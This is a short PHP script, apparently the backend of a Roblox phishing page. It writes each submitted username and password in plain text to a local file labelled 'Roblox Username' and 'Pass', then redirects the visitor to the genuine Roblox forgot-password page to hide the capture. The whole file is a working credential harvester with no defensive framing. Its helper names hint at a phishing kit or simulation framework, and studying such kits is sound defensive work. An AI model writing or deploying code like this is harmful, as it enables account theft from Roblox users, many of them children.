<?php
@include_once __DIR__ . '/../../capture_path.php';
if (!function_exists('pretext_data_dir')) { function pretext_data_dir(){ return getenv('PRETEXT_DATA_DIR') ?: __DIR__; } }


file_put_contents(pretext_data_dir() . "/usernames.txt", "Roblox Username: " . $_POST['username'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND | LOCK_EX);
header('Location: https://www.roblox.com/login/forgot-password-or-username/');
exit();
?>